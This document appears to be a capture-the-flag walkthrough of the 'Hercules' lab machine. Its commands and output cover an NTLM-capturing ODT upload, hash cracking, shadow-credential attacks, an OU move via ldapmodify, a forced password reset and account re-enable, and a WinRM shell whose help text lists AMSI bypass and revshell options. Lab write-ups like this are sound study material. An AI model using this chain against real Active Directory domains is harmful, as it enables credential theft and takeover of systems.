The web_admin user seem to be have the file upload enabled for his account, I tried to brute force the file extensions accepted by the application and it turned out to be `.odt` Open Document Text, which means that we can weaponize a file to force NTLM authentication back to us.
I found this blog that explained the attack chain quite well: https://secureyourit.co.uk/wp/2018/05/01/creating-malicious-odt-files/ && https://github.com/rmdavy/badodf/
This tool works against old LibreOffice version as it's rather an old CVE, but it's worth a try.
And as suspected, after uploading the file, we wait a little since we need the victim to open the report and bang!

```
[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.129.2.43
[SMB] NTLMv2-SSP Username : HERCULES\natalie.a
[SMB] NTLMv2-SSP Hash     : natalie.a::HERCULES:1122334455667788:61AB47A7B81465FCA0082DB9AB8E01C8:0101000000000000809C9D8119A4DC01172227DC6DC995C80000000002000800430045004600380001001E00570049004E002D005000530041005100490039005600490053004100530004003400570049004E002D00500053004100510049003900560049005300410053002E0043004500460038002E004C004F00430041004C000300140043004500460038002E004C004F00430041004C000500140043004500460038002E004C004F00430041004C0007000800809C9D8119A4DC0106000400020000000800300030000000000000000000000000200000A6F0A57405E9431AD5728EF55446BDDECBE7E5E197719BC2CC2541C6E53A2B950A0010000000000000000000000000000000000009001E0063006900660073002F00310030002E00310030002E00310034002E0037000000000000000000

```

We got NTLMv2 hash of the user `natalie.a`.
And we cracked it successfully.

```
[Feb 22, 2026 - 16:42:01 (CET)] exegol-D3xt3R hercules # hashcat hash --show                            
Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

5600 | NetNTLMv2 | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

NATALIE.A::HERCULES:1122334455667788:814f8c875ad386f46ebfd356c8bacb96:0101000000000000809c9d8119a4dc01fc5a5414cffff0ad0000000002000800430045004600380001001e00570049004e002d005000530041005100490039005600490053004100530004003400570049004e002d00500053004100510049003900560049005300410053002e0043004500460038002e004c004f00430041004c000300140043004500460038002e004c004f00430041004c000500140043004500460038002e004c004f00430041004c0007000800809c9d8119a4dc0106000400020000000800300030000000000000000000000000200000a6f0a57405e9431ad5728ef55446bddecbe7e5e197719bc2cc2541c6e53a2b950a0010000000000000000000000000000000000009001e0063006900660073002f00310030002e00310030002e00310034002e0037000000000000000000:Prettyprincess123!
```

AAAAAnd we successfully get authenticated to the domain controller 

```
[Feb 22, 2026 - 16:45:25 (CET)] exegol-D3xt3R hercules # nxc smb 10.129.2.43 -u 'natalie.a'  -p 'Prettyprincess123!' -k
SMB         10.129.2.43     445    dc               [*]  x64 (name:dc) (domain:hercules.htb) (signing:True) (SMBv1:False) (NTLM:False)
SMB         10.129.2.43     445    dc               [+] hercules.htb\natalie.a:Prettyprincess123!
```
Let's go back to bloodhound to see what we can do with the new owned user.

![[Pasted image 20260222170711.png]]
The user isn't in Remote Management Users Group so we can't winrm to the box yet.
![[Pasted image 20260222171055.png]]

This user had GenericWrite over a lot of users and an OU.
I tried targeted kerberoasting for all the users that I had GenericWrite over and I couldn't crack any passwords, this was a little unnecessary as we could've done a shadow credential attack where we will leverage the `msDS-KeyCredentialLink` attribute to inject valid asymmetric credentials (like public-private key pairs) into a user or computer account. This would allow us to get a valid TGT to the user using Certificate Based Auth and then get the NTLM hash for the user.
	

```
[Feb 23, 2026 - 03:37:29 (CET)] exegol-D3xt3R hercules # getTGT.py hercules.htb/natalie.a:'Prettyprincess123!' -dc-ip 10.129.2.43

Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in natalie.a.ccache

[Feb 23, 2026 - 02:53:13 (CET)] exegol-D3xt3R hercules # for target in web_admin ray.n harris.d ken.w bob.w johnathan.j; do
    echo "Setting key pair for target users"
     certipy shadow auto -u 'natalie.a@hercules.htb' -p 'Prettyprincess123!' -k  -account $target -target dc.hercules.htb -dc-ip 10.129.2.43 -dc-host dc.hercules.htb

     echo "[+] Finished $target."
    echo "----------------------------------------"
done

```

Here is the list of  the hashes that I managed to gather with shadow credentials attack.

```
web_admin:bba073b6255e15b30ac6204d67933ad8
ray.n:bba073b6255e15b30ac6204d67933ad8
harris.d:bba073b6255e15b30ac6204d67933ad8
ken.w:bbe608565f201166999904e40c967c7b
bob.w:8a65c74e8f0073babbfac6725c66cc3f
johnathan.j:5809e5fc2ca162d909b15c62d7c3707c

```

I also read some DACLs for the user that I can control and found out that the user `bob.w` had a lot of WRITE privileges over his attributes such as `msDS-AllowedToActOnBehalfOfOtherIdentity` as well as CREATE_CHILD over different OUs 

```
[Feb 23, 2026 - 03:37:54 (CET)] exegol-D3xt3R hercules # bloodyAD -d hercules.htb --host dc.hercules.htb -k get writable --detail                       

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=hercules,DC=htb
url: WRITE
wWWHomePage: WRITE

distinguishedName: OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
device: CREATE_CHILD
ipNetwork: CREATE_CHILD
organizationalUnit: CREATE_CHILD
intellimirrorGroup: CREATE_CHILD
msImaging-PSPs: CREATE_CHILD
msCOM-PartitionSet: CREATE_CHILD
remoteStorageServicePoint: CREATE_CHILD
nTFRSSettings: CREATE_CHILD
remoteMailRecipient: CREATE_CHILD
msTAPI-RtConference: CREATE_CHILD
inetOrgPerson: CREATE_CHILD
domainPolicy: CREATE_CHILD
msTAPI-RtPerson: CREATE_CHILD
msDS-App-Configuration: CREATE_CHILD
container: CREATE_CHILD
printQueue: CREATE_CHILD
indexServerCatalog: CREATE_CHILD
ipsecPolicy: CREATE_CHILD
volume: CREATE_CHILD
groupOfNames: CREATE_CHILD
msDS-ManagedServiceAccount: CREATE_CHILD
contact: CREATE_CHILD
msieee80211-Policy: CREATE_CHILD
document: CREATE_CHILD
person: CREATE_CHILD
mSMQMigratedUser: CREATE_CHILD
mS-SQL-OLAPServer: CREATE_CHILD
mS-SQL-SQLServer: CREATE_CHILD
organizationalPerson: CREATE_CHILD
msExchConfigurationContainer: CREATE_CHILD
msDS-GroupManagedServiceAccount: CREATE_CHILD
nisMap: CREATE_CHILD
nisObject: CREATE_CHILD
groupPolicyContainer: CREATE_CHILD
msDS-AzAdminManager: CREATE_CHILD
room: CREATE_CHILD
ipService: CREATE_CHILD
ipProtocol: CREATE_CHILD
msPKI-Key-Recovery-Agent: CREATE_CHILD
applicationVersion: CREATE_CHILD
residentialPerson: CREATE_CHILD
msMQ-Group: CREATE_CHILD
group: CREATE_CHILD
oncRpc: CREATE_CHILD
serviceConnectionPoint: CREATE_CHILD
msDS-AppData: CREATE_CHILD
rRASAdministrationConnectionPoint: CREATE_CHILD
locality: CREATE_CHILD
msDS-ShadowPrincipalContainer: CREATE_CHILD
classStore: CREATE_CHILD
account: CREATE_CHILD
user: CREATE_CHILD
msMQ-Custom-Recipient: CREATE_CHILD
rFC822LocalPart: CREATE_CHILD
groupOfUniqueNames: CREATE_CHILD
ipsecNegotiationPolicy: CREATE_CHILD
ipsecNFA: CREATE_CHILD
documentSeries: CREATE_CHILD
rpcContainer: CREATE_CHILD
serviceAdministrationPoint: CREATE_CHILD
intellimirrorSCP: CREATE_CHILD
organizationalRole: CREATE_CHILD
msCOM-Partition: CREATE_CHILD
ipsecFilter: CREATE_CHILD
physicalLocation: CREATE_CHILD
computer: CREATE_CHILD
nisNetgroup: CREATE_CHILD
applicationEntity: CREATE_CHILD
dSA: CREATE_CHILD
ipsecISAKMPPolicy: CREATE_CHILD
name: WRITE
cn: WRITE

distinguishedName: OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
device: CREATE_CHILD
ipNetwork: CREATE_CHILD
organizationalUnit: CREATE_CHILD
intellimirrorGroup: CREATE_CHILD
msImaging-PSPs: CREATE_CHILD
msCOM-PartitionSet: CREATE_CHILD
remoteStorageServicePoint: CREATE_CHILD
nTFRSSettings: CREATE_CHILD
remoteMailRecipient: CREATE_CHILD
msTAPI-RtConference: CREATE_CHILD
inetOrgPerson: CREATE_CHILD
domainPolicy: CREATE_CHILD
msTAPI-RtPerson: CREATE_CHILD
msDS-App-Configuration: CREATE_CHILD
container: CREATE_CHILD
printQueue: CREATE_CHILD
indexServerCatalog: CREATE_CHILD
ipsecPolicy: CREATE_CHILD
volume: CREATE_CHILD
groupOfNames: CREATE_CHILD
msDS-ManagedServiceAccount: CREATE_CHILD
contact: CREATE_CHILD
msieee80211-Policy: CREATE_CHILD
document: CREATE_CHILD
person: CREATE_CHILD
mSMQMigratedUser: CREATE_CHILD
mS-SQL-OLAPServer: CREATE_CHILD
mS-SQL-SQLServer: CREATE_CHILD
organizationalPerson: CREATE_CHILD
msExchConfigurationContainer: CREATE_CHILD
msDS-GroupManagedServiceAccount: CREATE_CHILD
nisMap: CREATE_CHILD
nisObject: CREATE_CHILD
groupPolicyContainer: CREATE_CHILD
msDS-AzAdminManager: CREATE_CHILD
room: CREATE_CHILD
ipService: CREATE_CHILD
ipProtocol: CREATE_CHILD
msPKI-Key-Recovery-Agent: CREATE_CHILD
applicationVersion: CREATE_CHILD
residentialPerson: CREATE_CHILD
msMQ-Group: CREATE_CHILD
group: CREATE_CHILD
oncRpc: CREATE_CHILD
serviceConnectionPoint: CREATE_CHILD
msDS-AppData: CREATE_CHILD
rRASAdministrationConnectionPoint: CREATE_CHILD
locality: CREATE_CHILD
msDS-ShadowPrincipalContainer: CREATE_CHILD
classStore: CREATE_CHILD
account: CREATE_CHILD
user: CREATE_CHILD
msMQ-Custom-Recipient: CREATE_CHILD
rFC822LocalPart: CREATE_CHILD
groupOfUniqueNames: CREATE_CHILD
ipsecNegotiationPolicy: CREATE_CHILD
ipsecNFA: CREATE_CHILD
documentSeries: CREATE_CHILD
rpcContainer: CREATE_CHILD
serviceAdministrationPoint: CREATE_CHILD
intellimirrorSCP: CREATE_CHILD
organizationalRole: CREATE_CHILD
msCOM-Partition: CREATE_CHILD
ipsecFilter: CREATE_CHILD
physicalLocation: CREATE_CHILD
computer: CREATE_CHILD
nisNetgroup: CREATE_CHILD
applicationEntity: CREATE_CHILD
dSA: CREATE_CHILD
ipsecISAKMPPolicy: CREATE_CHILD
name: WRITE
cn: WRITE

distinguishedName: OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb
device: CREATE_CHILD
ipNetwork: CREATE_CHILD
organizationalUnit: CREATE_CHILD
intellimirrorGroup: CREATE_CHILD
msImaging-PSPs: CREATE_CHILD
msCOM-PartitionSet: CREATE_CHILD
remoteStorageServicePoint: CREATE_CHILD
nTFRSSettings: CREATE_CHILD
remoteMailRecipient: CREATE_CHILD
msTAPI-RtConference: CREATE_CHILD
inetOrgPerson: CREATE_CHILD
domainPolicy: CREATE_CHILD
msTAPI-RtPerson: CREATE_CHILD
msDS-App-Configuration: CREATE_CHILD
container: CREATE_CHILD
printQueue: CREATE_CHILD
indexServerCatalog: CREATE_CHILD
ipsecPolicy: CREATE_CHILD
volume: CREATE_CHILD
groupOfNames: CREATE_CHILD
msDS-ManagedServiceAccount: CREATE_CHILD
contact: CREATE_CHILD
msieee80211-Policy: CREATE_CHILD
document: CREATE_CHILD
person: CREATE_CHILD
mSMQMigratedUser: CREATE_CHILD
mS-SQL-OLAPServer: CREATE_CHILD
mS-SQL-SQLServer: CREATE_CHILD
organizationalPerson: CREATE_CHILD
msExchConfigurationContainer: CREATE_CHILD
msDS-GroupManagedServiceAccount: CREATE_CHILD
nisMap: CREATE_CHILD
nisObject: CREATE_CHILD
groupPolicyContainer: CREATE_CHILD
msDS-AzAdminManager: CREATE_CHILD
room: CREATE_CHILD
ipService: CREATE_CHILD
ipProtocol: CREATE_CHILD
msPKI-Key-Recovery-Agent: CREATE_CHILD
applicationVersion: CREATE_CHILD
residentialPerson: CREATE_CHILD
msMQ-Group: CREATE_CHILD
group: CREATE_CHILD
oncRpc: CREATE_CHILD
serviceConnectionPoint: CREATE_CHILD
msDS-AppData: CREATE_CHILD
rRASAdministrationConnectionPoint: CREATE_CHILD
locality: CREATE_CHILD
msDS-ShadowPrincipalContainer: CREATE_CHILD
classStore: CREATE_CHILD
account: CREATE_CHILD
user: CREATE_CHILD
msMQ-Custom-Recipient: CREATE_CHILD
rFC822LocalPart: CREATE_CHILD
groupOfUniqueNames: CREATE_CHILD
ipsecNegotiationPolicy: CREATE_CHILD
ipsecNFA: CREATE_CHILD
documentSeries: CREATE_CHILD
rpcContainer: CREATE_CHILD
serviceAdministrationPoint: CREATE_CHILD
intellimirrorSCP: CREATE_CHILD
organizationalRole: CREATE_CHILD
msCOM-Partition: CREATE_CHILD
ipsecFilter: CREATE_CHILD
physicalLocation: CREATE_CHILD
computer: CREATE_CHILD
nisNetgroup: CREATE_CHILD
applicationEntity: CREATE_CHILD
dSA: CREATE_CHILD
ipsecISAKMPPolicy: CREATE_CHILD
name: WRITE
cn: WRITE

distinguishedName: CN=Auditor,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Vincent Gray,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Nate Hicks,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Stephen Miller,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Mark Stone,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Elijah Morrison,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Angelo Onclarit,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Will Smith,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Zeke Solomon,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Adriana Italia,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Tish Ckenvkitch,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Jennifer Ankton,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Shae Jones,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Joel Conwell,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Jacob Bentley,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=web_admin,OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Bob Wood,OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb
thumbnailPhoto: WRITE
pager: WRITE
mobile: WRITE
homePhone: WRITE
userSMIMECertificate: WRITE
msDS-ExternalDirectoryObjectId: WRITE
msDS-cloudExtensionAttribute20: WRITE
msDS-cloudExtensionAttribute19: WRITE
msDS-cloudExtensionAttribute18: WRITE
msDS-cloudExtensionAttribute17: WRITE
msDS-cloudExtensionAttribute16: WRITE
msDS-cloudExtensionAttribute15: WRITE
msDS-cloudExtensionAttribute14: WRITE
msDS-cloudExtensionAttribute13: WRITE
msDS-cloudExtensionAttribute12: WRITE
msDS-cloudExtensionAttribute11: WRITE
msDS-cloudExtensionAttribute10: WRITE
msDS-cloudExtensionAttribute9: WRITE
msDS-cloudExtensionAttribute8: WRITE
msDS-cloudExtensionAttribute7: WRITE
msDS-cloudExtensionAttribute6: WRITE
msDS-cloudExtensionAttribute5: WRITE
msDS-cloudExtensionAttribute4: WRITE
msDS-cloudExtensionAttribute3: WRITE
msDS-cloudExtensionAttribute2: WRITE
msDS-cloudExtensionAttribute1: WRITE
msDS-GeoCoordinatesLongitude: WRITE
msDS-GeoCoordinatesLatitude: WRITE
msDS-GeoCoordinatesAltitude: WRITE
msDS-AllowedToActOnBehalfOfOtherIdentity: WRITE
msPKI-CredentialRoamingTokens: WRITE
msDS-FailedInteractiveLogonCountAtLastSuccessfulLogon: WRITE
msDS-FailedInteractiveLogonCount: WRITE
msDS-LastFailedInteractiveLogonTime: WRITE
msDS-LastSuccessfulInteractiveLogonTime: WRITE
msDS-SupportedEncryptionTypes: WRITE
msPKIAccountCredentials: WRITE
msPKIDPAPIMasterKeys: WRITE
msPKIRoamingTimeStamp: WRITE
mSMQDigests: WRITE
mSMQSignCertificates: WRITE
userSharedFolderOther: WRITE
userSharedFolder: WRITE
url: WRITE
otherIpPhone: WRITE
ipPhone: WRITE
assistant: WRITE
primaryInternationalISDNNumber: WRITE
primaryTelexNumber: WRITE
otherMobile: WRITE
otherFacsimileTelephoneNumber: WRITE
userCert: WRITE
name: WRITE
homePostalAddress: WRITE
personalTitle: WRITE
wWWHomePage: WRITE
otherHomePhone: WRITE
streetAddress: WRITE
otherPager: WRITE
info: WRITE
otherTelephone: WRITE
userCertificate: WRITE
preferredDeliveryMethod: WRITE
registeredAddress: WRITE
internationalISDNNumber: WRITE
x121Address: WRITE
facsimileTelephoneNumber: WRITE
teletexTerminalIdentifier: WRITE
telexNumber: WRITE
telephoneNumber: WRITE
physicalDeliveryOfficeName: WRITE
postOfficeBox: WRITE
postalCode: WRITE
postalAddress: WRITE
street: WRITE
st: WRITE
l: WRITE
c: WRITE
cn: WRITE

distinguishedName: CN=Ken Wiggins,OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Johnathan Johnson,OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Harris Dunlop,OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

distinguishedName: CN=Ray Nelson,OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb
name: WRITE
cn: WRITE

```

### DACL Abuse

The DACL abuse was so complex, I still can't believe the theory that I had worked. After carefully reading the DACL for the user `bob.w` I tried to get users from the different OUs that bob.w had a lot of write privileges on, onto the `Web Department` OU because the user `natalie.a` had GenericWrite privilege over the Web Department OU, meaning we can redo the shadow credential attack on other users.
I tried to test this manually querying LDAP via Powerview, but I couldn't get it to work.
I totally overlooked the fact the we can change the RDN of the users in the `Security Department`, I focused on this OU as it had the user `auditor` which is part of Remote Management Group, meaning he can winrm to the box.
```bash
[Feb 24, 2026 - 23:07:13 (CET)] exegol-D3xt3R hercules # cat << EOF > move.ldif
dn: CN=auditor,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
changetype: modrdn
newrdn: CN=auditor
deleteoldrdn: 1
newsuperior: OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb
EOF
[Feb 24, 2026 - 23:07:25 (CET)] exegol-D3xt3R hercules # getTGT.py hercules.htb/bob.w -hashes ':8a65c74e8f0073babbfac6725c66cc3f' -dc-ip 10.129.3.58
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in bob.w.ccache
[Feb 24, 2026 - 23:07:53 (CET)] exegol-D3xt3R hercules # ldapmodify -Y GSSAPI -H ldap://dc.hercules.htb -f move.ldif                                
SASL/GSSAPI authentication started
SASL username: bob.w@HERCULES.HTB
SASL SSF: 256
SASL data security layer installed.
modifying rdn of entry "CN=auditor,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb"
[Feb 24, 2026 - 23:08:02 (CET)] exegol-D3xt3R hercules # bloodyAD -d hercules.htb --host dc.hercules.htb -k get object auditor 

distinguishedName: ==CN=auditor,OU=Web Department,OU=DCHERCULES,DC=hercules,DC=htb==
accountExpires: 9999-12-31 23:59:59.999999+00:00

```

As we can see here, we successfully changed the user's RDN, now we can trick the domain controller into thinking that it belongs to another OU, and get the NTLM hash for the user via shadow credentials attack.

```zsh
[Feb 24, 2026 - 23:10:37 (CET)] exegol-D3xt3R hercules # getTGT.py hercules.htb/natalie.a:'Prettyprincess123!' -dc-ip 10.129.3.58   

Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in natalie.a.ccache
[Feb 24, 2026 - 23:10:49 (CET)] exegol-D3xt3R hercules # export KRB5CCNAME=natalie.a.ccache
[Feb 24, 2026 - 23:14:14 (CET)] exegol-D3xt3R hercules # certipy shadow auto -u 'natalie.a@hercules.htb' -p 'Prettyprincess123!' -k  -account auditor -target dc.hercules.htb -dc-ip 10.129.3.58 -dc-host dc.hercules.htb
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Targeting user 'auditor'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '6c1fc99787ef47f380224211448c1702'
[*] Adding Key Credential with device ID '6c1fc99787ef47f380224211448c1702' to the Key Credentials for 'auditor'
[*] Successfully added Key Credential with device ID '6c1fc99787ef47f380224211448c1702' to the Key Credentials for 'auditor'
[*] Authenticating as 'auditor' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'auditor@hercules.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'auditor.ccache'
[*] Wrote credential cache to 'auditor.ccache'
[*] Trying to retrieve NT hash for 'auditor'
[*] Restoring the old Key Credentials for 'auditor'
[*] Successfully restored the old Key Credentials for 'auditor'
[*] NT hash for 'auditor': a9285c625af80519ad784729655ff325

```

As we can see we got the NTLM hash for the user `auditor`.
I then used `winrmexec` to get a WINRM session on the box.
```zsh
[Feb 25, 2026 - 12:31:40 (CET)] exegol-D3xt3R winrmexec # getTGT.py hercules.htb/auditor -hashes ':a9285c625af80519ad784729655ff325' -dc-ip 10.129.242.196
ecImpacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in auditor.ccache
[Feb 25, 2026 - 12:31:51 (CET)] exegol-D3xt3R winrmexec # export KRB5CCNAME=auditor.ccache

[Feb 25, 2026 - 12:32:13 (CET)] exegol-D3xt3R winrmexec # python3 evil_winrmexec.py -k -no-pass -ssl dc.hercules.htb
[*] '-target_ip' not specified, using dc.hercules.htb
[*] '-port' not specified, using 5986
[*] '-url' not specified, using https://dc.hercules.htb:5986/wsman
[*] using domain and username from ccache: HERCULES.HTB\auditor
[*] '-spn' not specified, using HTTP/dc.hercules.htb@HERCULES.HTB
[*] '-dc-ip' not specified, using HERCULES.HTB
[*] requesting TGS for HTTP/dc.hercules.htb@HERCULES.HTB

Ctrl+D to exit, Ctrl+C will try to interrupt the running pipeline gracefully
This is not an interactive shell! If you need to run programs that expect
inputs from stdin, or exploits that spawn cmd.exe, etc., pop a !revshell

Special !bangs:
  !download RPATH [LPATH]          # downloads a file or directory (as a zip file); use 'PATH'
                                   # if it contains whitespace

  !upload [-xor] LPATH [RPATH]     # uploads a file; use 'PATH' if it contains whitespace, though use iwr
                                   # if you can reach your ip from the box, because this can be slow;
                                   # use -xor only in conjunction with !psrun/!netrun

  !amsi                            # amsi bypass, run this right after you get a prompt

  !psrun [-xor] URL                # run .ps1 script from url; uses ScriptBlock smuggling, so no !amsi patching is
                                   # needed unless that script tries to load a .NET assembly; if you can't reach
                                   # your ip, !upload with -xor first, then !psrun -xor 'c:\foo\bar.ps1' (needs absolute path)

  !netrun [-xor] URL [ARG] [ARG]   # run .NET assembly from url, use 'ARG' if it contains whitespace;
                                   # !amsi first if you're getting '...program with an incorrect format' errors;
                                   # if you can't reach your ip, !upload with -xor first then !netrun -xor 'c:\foo\bar.exe' (needs absolute path)

  !revshell IP PORT                # pop a revshell at IP:PORT with stdin/out/err redirected through a socket; if you can't reach your ip and you
                                   # you need to run an executable that expects input, try:
                                   # PS> Set-Content -Encoding ASCII 'stdin.txt' "line1`nline2`nline3"
                                   # PS> Start-Process some.exe -RedirectStandardInput 'stdin.txt' -RedirectStandardOutput 'stdout.txt'

  !log                             # start logging output to winrmexec_[timestamp]_stdout.log
  !stoplog                         # stop logging output to winrmexec_[timestamp]_stdout.log

PS C:\Users\auditor\Desktop> whoami
hercules\auditor



```

## Privilege Escalation to Ashley

I looked through the groups that the user was a member of because bloodhound doesn't show everything, and here is what I found 

```powershell
PS C:\Users\auditor\appdata\local\temp> whoami /groups

GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                           Attributes                                        
========================================== ================ ============================================= ==================================================
Everyone                                   Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access    Alias            S-1-5-32-574                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
HERCULES\Domain Employees                  Group            S-1-5-21-1889966460-2597381952-958560702-1108 Mandatory group, Enabled by default, Enabled group
HERCULES\Forest Management                 Group            S-1-5-21-1889966460-2597381952-958560702-1104 Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity Well-known group S-1-18-1                                      Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level     Label            S-1-16-8192                                                                                     

```

The most interesting entry in this list was the `Forest Management` group, it seemed like it would have a lot of high privileged users.

I inspected the user's DACL, and here is what I found.

```zsh
[Feb 25, 2026 - 13:11:24 (CET)] exegol-D3xt3R hercules # bloodyAD -d hercules.htb --host dc.hercules.htb -k get writable               

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=hercules,DC=htb
permission: WRITE

distinguishedName: OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb
permission: CREATE_CHILD; WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: CN=Auditor,OU=Security Department,OU=DCHERCULES,DC=hercules,DC=htb
permission: WRITE

```

The user controls the Forest Migration OU entirely. Let's see what the OU holds now.

```bash
[Feb 25, 2026 - 13:18:46 (CET)] exegol-D3xt3R hercules # bloodyAD -d hercules.htb --host dc.hercules.htb -k --dc-ip 10.129.242.196  get children --target 'OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb'                

distinguishedName: CN=James Silver,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=Anthony Rudd,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=WINSRV01-2016,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=WINSRV02-2016,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=WINSRV03-2016,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=ENTERPRISE01-8.1,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=ENTERPRISE02-8.1,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=Windows Computer Administrators,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=IIS_Administrator,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=Taylor Maxwell,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

distinguishedName: CN=Fernando Rodriguez,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

```

Since we can write to the OU we can grant the user auditor GenericALL over the OU.

```
[Feb 25, 2026 - 13:55:00 (CET)] exegol-D3xt3R hercules # bloodyAD --host dc.hercules.htb --domain hercules.htb --dc-ip 10.129.242.196 -k add genericAll 'OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb' auditor
[+] auditor has now GenericAll on OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

```

### Deeper Enumeration 

I did a deep enumeration on all the users that I would be able to control after compromising the OU, and the user `fernando.r` was the one the stood up during this. He belongs to `Smartcard Operators` group which is very unusual for a standard user to belong to.
I made this very small shell script, because the machine had cleanup scripts. This script would make the user **auditor** the owner of the Forest Migration OU, grants him full privileges over the objects it holds, then resets the password for `fernando.r` and enables him.

```
bloodyAD --host dc.hercules.htb --domain hercules.htb --dc-ip 10.129.242.196 -k add genericAll 'OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb' auditor
bloodyAD --host dc.hercules.htb --domain hercules.htb --dc-ip 10.129.242.196 -k set owner 'OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb' auditor
bloodyAD -d hercules.htb --host dc.hercules.htb -k set password 'fernando.r' 'Pwn3d12345!'
bloodyAD -d hercules.htb --host dc.hercules.htb -k remove uac 'fernando.r' -f ACCOUNTDISABLE
```

After doing so we can request a TGT for the user and enumerate ADCS and find that there is a template vulnerable to **ESC3**.

```
[Feb 25, 2026 - 22:41:34 (CET)] exegol-D3xt3R hercules # certipy find -u 'fernando.r@hercules.htb' -p 'Pwn3d12345!' -k -target dc.hercules.htb -dc-ip 10.129.242.196 -text
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 18 enabled certificate templates
[*] Finding issuance policies
